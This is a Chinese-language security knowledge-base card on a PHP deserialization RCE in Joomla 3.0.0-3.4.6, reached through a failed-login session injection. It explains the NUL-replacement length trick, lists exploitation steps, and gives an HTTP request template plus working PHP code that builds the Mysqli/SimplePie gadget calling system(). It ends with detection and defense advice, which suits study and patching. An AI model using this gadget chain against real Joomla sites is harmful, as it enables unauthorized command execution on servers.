---
id: web-php-deserialization-joomla3-login-session-null-replace-rce
title: Joomla 3.0.0-3.4.6 登录表单会话注入 RCE：登录失败写 session + 可逆 NUL 替换逃逸接 Mysqli/SimplePie 链
type: scenario
domain: web
path: web/php/deserialization
technique: joomla3-login-session-null-replace-object-injection-rce
tags:
- php
- joomla
- deserialization
- session
- object-injection
- rce
- null-byte
- cve-2015-8562
cve: []
severity: critical
confidence: high
affected_versions: Joomla 3.0.0-3.4.6
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1253
  verified_at: '2026-12-14T14:33:59+08:00'
  notes: 已对照原文核对；loadSession/session_set_save_handler、登录失败 setUserState、write/read 的 NUL*NUL 可逆替换、Mysqli/SimplePie 链与 POST 响应 uid=33(www-data) 均与截图一致；PHP 版本边界按原文注明；CVE-2015-8562 为卡片补充关联（原文未标注）
url: /docs/web/php/deserialization/web-php-deserialization-joomla3-login-session-null-replace-rce/
draft: false
kb_aliases:
- Joomla 登录表单会话注入
- Joomla 3.4.6 未授权 RCE
- JSessionStorageDatabase 反序列化
- 登录失败 session 注入
- session_set_save_handler 反序列化
- Joomla 可逆替换逃逸
---

## 一句话结论

Joomla 3.0.0-3.4.6 默认用数据库存 session：向登录接口提交特制的 username/password，登录失败时 Joomla 把登录数据 `setUserState` 写进 session 并入库；`JSessionStorageDatabase::write/read` 对 NUL 的可逆替换（3 字节 NUL*NUL ↔ 6 字节字面 `\0\0\0`）让读取后的序列化串实际变短、声明长度不变，password 中预置的序列化片段被解析为新的对象属性，接 `JDatabaseDriverMysqli::__destruct → SimplePie::init → call_user_func` 链即可执行系统命令——无需数据库权限，只需能访问登录表单；利用还受 PHP 版本限制（高版本 PHP 如 5.6.40 不成功）。

## 原理

- **会话生命周期**：`index.php` 的 `JFactory::getApplication('site')` 实例化 `JApplicationCms`，构造函数调用 `loadSession()` → `JSession::start()` → `JSessionStorage` 父类构造函数执行 `session_set_save_handler($this, open/close/read/write/destroy/gc)`，随后 `session_start()` 触发存储类的 `read()`；脚本结束（含登录失败后的 `redirect` 里 `exit()`）触发 `write()`，把 session 写入 `#__session` 表。
- **登录数据进 session**：`UsersControllerUser::login()` 从 POST 取 `username`（USERNAME 过滤）与 `password`（RAW），登录失败时 `$app->setUserState('users.login.form.data', $data)` 把数组写入 session registry；下一次请求读 session 时即对这段序列化数据做 `unserialize()`。
- **可逆替换破坏长度不变量**：`write()` 执行 `str_replace(chr(0).'*'.chr(0), '\0\0\0', $data)`（3 字节 → 6 字符），`read()` 反向替换（6 字符 → 3 字节）。写入时 username 中放入大量字面 `\0\0\0`，读取后每组净缩短 3 字节，而 `s:<N>` 声明长度仍是写入前的值，解析器会继续向后吞掉 password 字段的结构字符；password 值中预置 `";s:<n>:"<属性名>";O:...`，被吞并后正好成为 username 对象的新属性，实现任意对象注入（细节算术见关联卡）。
- **POP 链**：注入的对象若是 `JDatabaseDriverMysqli`，其 `__destruct()` 调用 `disconnect()`，遍历 `disconnectHandlers` 执行 `call_user_func_array([$simplepie,'init'], [&$db])`；`SimplePie::init()` 在 `cache=true` 且 `parse_url(feed_url)['scheme']` 非空时执行 `call_user_func($cache_name_function, $feed_url)`——设 `cache_name_function='system'`、`feed_url='http://www.baidu.com;id'`，shell 依次执行 URL 与 `id`，命令输出回显在响应中。
- **PHP 版本边界**：原文注明高版本 PHP（如 5.6.40）利用失败，与 PHP 对 session 的处理机制变化有关；测试环境 PHP 5.5.9 + Apache + Ubuntu 14.04 + Joomla 3.4.6 成功。
- **为什么成立**：登录失败路径把完全用户可控的字符串写入 session，而 session 存取的可逆转义改变了序列化文本长度，`unserialize` 前没有类白名单或签名校验，Joomla 3 又自带可用的魔术方法 gadget。

## 触发条件

- 目标为 Joomla 3.0.0-3.4.6（原文标题与测试环境），默认数据库 session 存储。
- PHP 版本处于可利用区间（原文 PHP 5.5.9 可、5.6.40 不可），`assert` 等函数行为随版本不同。
- 登录接口可访问（`index.php?option=com_users&task=user.login`），登录失败会把表单数据写入 session。
- 会话数据未做签名/HMAC 或 `allowed_classes` 白名单，目标 classpath 含 `JDatabaseDriverMysqli`、`SimplePie`。

## 利用步骤

1. 访问首页获取 session Cookie（如 `XDEBUG_SESSION=...; <hash>=...`）。
2. 按关联卡的算式构造 username（大量字面 `\0\0\0` 组，使读取后缩短量与要吞掉的 password 结构前缀对齐）与 password（`<凑长前段>";s:<n>:"<属性>";<序列化 gadget>`），gadget 用 `JDatabaseDriverMysqli` + `SimplePie`（`cache_name_function='system'`，`feed_url='http://www.baidu.com;id'`）。
3. 向登录接口 POST `task=user.login&option=com_users&username=<构造值>&password=<构造值>`（需带 CSRF token），使登录失败、数据写入 session。
4. 携带同一 Cookie 再次请求首页，触发 session 读取与 `unserialize`，`__destruct` 执行命令。
5. 在响应/SQL 错误回显或带外通道确认命令输出（原文响应中可见 `uid=33(www-data)`），随后换成实际利用命令。

## PoC

原文请求形态（payload 已省略为占位）：

```http
POST /Joomla/ HTTP/1.1
Host: target
Connection: close
Content-Type: application/x-www-form-urlencoded
Cookie: XDEBUG_SESSION=PHPSTORM; <session_name>=<session_id>
Content-Length: 737

CSRF-Token=<token>&task=user.login&option=com_users&username=\0\0\0...(27组)&password=AAA";s:3:"233":<序列化 payload>
```

gadget 构造（与库中 Mysqli/SimplePie 卡同链，参数换成原文的 system 形态）：

```php
$function = 'system';
$argument = 'http://www.baidu.com;id';
$simplepie = new SimplePie($argument, true, new JDatabaseDriverMysql(), $function);
$obj = new JDatabaseDriverMysqli(new JSimplepieFactory(), true, array(array($simplepie, 'init')));
echo urlencode(serialize($obj));   // 填入 password 的序列化 payload 位置
```

说明：username/password 的精确长度对齐与吞并字节数见 [[web-php-deserialization-reversible-null-replace-shortening-object-injection]]；原文响应中 SQL 报错页回显了 `id` 的输出，证明命令执行。

## 变体与关联

- 可逆 NUL 替换的长度错位机制与精确算式见 [[web-php-deserialization-reversible-null-replace-shortening-object-injection]]；本卡是它在 Joomla 登录表单入口上的完整利用。
- gadget 链细节见 [[web-php-deserialization-joomla3-mysqli-simplepie-assert-rce]]（该卡用数据库写 session 作入口，本卡用未授权登录表单，无需数据库权限）。
- 直接改 `#__session` 表 data 字段的入口见 [[web-php-deserialization-joomla-db-session-unserialize]]；与 CVE-2015-8562 的 User-Agent 入口同源，均为用户可控数据进 session 后触发同一逃逸。
- 变体：登录表单之外，任何被写入 session 的用户可控字段（User-Agent、语言、返回 URL 等）都可作为载体；gadget 可换 assert/其他回调。
- 边界：PHP 高版本（原文 5.6.40）不成功；Joomla 3.4.7+ 对 session 数据加 Base64 包装、会话存储改文件/Redis、或 `unserialize` 加白名单时链断。

## 检测与防御

- 检测：登录 POST 的 username/password 中出现成组字面 `\0\0\0`、`";s:`、`O:` 等序列化结构；登录失败后同一 session 立即再次请求；响应中出现命令输出或 `JDatabaseDriverMysqli`/`SimplePie` 相关报错。
- 防御：升级 Joomla 到受支持版本；session 数据签名/HMAC 或服务端加密存储；`unserialize` 使用 `allowed_classes` 白名单；生产 PHP 关闭 `assert` 字符串求值（`zend.assertions=-1`）；WAF 拦截登录参数中的 NUL 转义与序列化特征。
